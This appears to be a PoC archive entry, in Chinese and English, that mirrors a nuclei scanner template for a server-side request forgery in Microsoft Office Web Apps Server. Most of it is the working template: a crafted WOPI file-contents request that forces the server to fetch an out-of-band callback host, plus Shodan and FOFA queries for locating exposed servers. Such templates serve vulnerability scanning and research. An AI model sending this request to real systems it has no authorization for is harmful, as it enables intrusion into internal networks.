---
title: 'office-webapps-ssrf: Office Web Apps Server Full Read - Server Side Request Forgery'
cve: ''
severity: 高危
type: ''
vendor: microsoft
product: Office Web Apps
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/microsoft/office-webapps-ssrf.yaml
biupoc_url: https://poc.biu.life/ti/xLCaNDvVN8Zh-xRwax4pV3mlvQl4uI30ZGrGgF4oQlvxYtizM6YDeR0JNPMEePDOuLfOgvKmtYtWf0kwkdaPrYHE8p1wnYNfsAubdaqDNo4Hd_LCcyyAnIv1cqB4SIo
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/microsoft/office-webapps-ssrf.yaml
- https://www.mdsec.co.uk/2022/10/microsoft-office-online-server-remote-code-execution/
- https://s4e.io/tools/office-web-apps-server-server-side-request-forgery
- https://borncity.com/win/2022/11/13/microsoft-office-online-server-unfixed-rce-vulnerability/
- https://starlabs.sg/blog/2022/10-microsoft-sharepoint-server-post-authentication-server-side-request-forgery-vulnerability/
---

# office-webapps-ssrf: Office Web Apps Server Full Read - Server Side Request Forgery

> 数据来源：[BiuPoC](https://poc.biu.life/ti/xLCaNDvVN8Zh-xRwax4pV3mlvQl4uI30ZGrGgF4oQlvxYtizM6YDeR0JNPMEePDOuLfOgvKmtYtWf0kwkdaPrYHE8p1wnYNfsAubdaqDNo4Hd_LCcyyAnIv1cqB4SIo) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Office Web Apps
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Office Web Apps Server Full Read is vulnerable to SSRF.

## PoC

```yaml
id: office-webapps-ssrf

info:
  name: Office Web Apps Server Full Read - Server Side Request Forgery
  author: DhiyaneshDK
  severity: high
  description: Office Web Apps Server Full Read is vulnerable to SSRF.
  reference:
    - https://drive.google.com/file/d/1aeNq_5wVwHRR1np1jIRQM1hocrgcZ6Qu/view#page=37
    - https://drive.google.com/file/d/1aeNq_5wVwHRR1np1jIRQM1hocrgcZ6Qu/view#page=38
  classification:
    cpe: cpe:2.3:a:microsoft:office_web_apps_server:*:*:*:*:*:*:*:*
    cwe-id: CWE-918
  metadata:
    verified: true
    max-request: 1
    shodan-query: html:"Provide a link that opens Word"
    fofa-query: body="Provide a link that opens Word"
    product: office_web_apps_server
    vendor: microsoft
  tags: microsoft,office-webapps,redirect,vuln
variables:
  oast: "{{interactsh-url}}"
  string: "{{to_lower(rand_text_alpha(4))}}"

http:
  - raw:
      - |
        GET /oh/wopi/files/@/wFileId/contents?wFileId=http://{{oast}}/{{string}}.xlsx%3fbody={{string}}%26header=Location:http://oast.pro%26status=302&access_token_ttl=0 HTTP/1.1
        Host: {{Hostname}}

    matchers:
      - type: dsl
        dsl:
          - contains(interactsh_protocol, 'http') || contains(interactsh_protocol, 'dns')
          - contains(body,'<h1> Interactsh Server </h1>')
          - status_code == 200
        condition: and
# digest: 4a0a00473045022100f0a068fcb708194365a3d4d4c3e1c2192a5340a43eaae418d7ad709d6b0b70d60220788910dcd2bfc0bf4539389911613945ecc8489834f0bfc6cadf9ade83354af5:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_office-webapps-ssrf-office-web-apps-server-full-read-server-side-request-forgery.yaml`](../../pocs/2025/2025_office-webapps-ssrf-office-web-apps-server-full-read-server-side-request-forgery.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/microsoft/office-webapps-ssrf.yaml
- https://www.mdsec.co.uk/2022/10/microsoft-office-online-server-remote-code-execution/
- https://s4e.io/tools/office-web-apps-server-server-side-request-forgery
- https://borncity.com/win/2022/11/13/microsoft-office-online-server-unfixed-rce-vulnerability/
- https://starlabs.sg/blog/2022/10-microsoft-sharepoint-server-post-authentication-server-side-request-forgery-vulnerability/
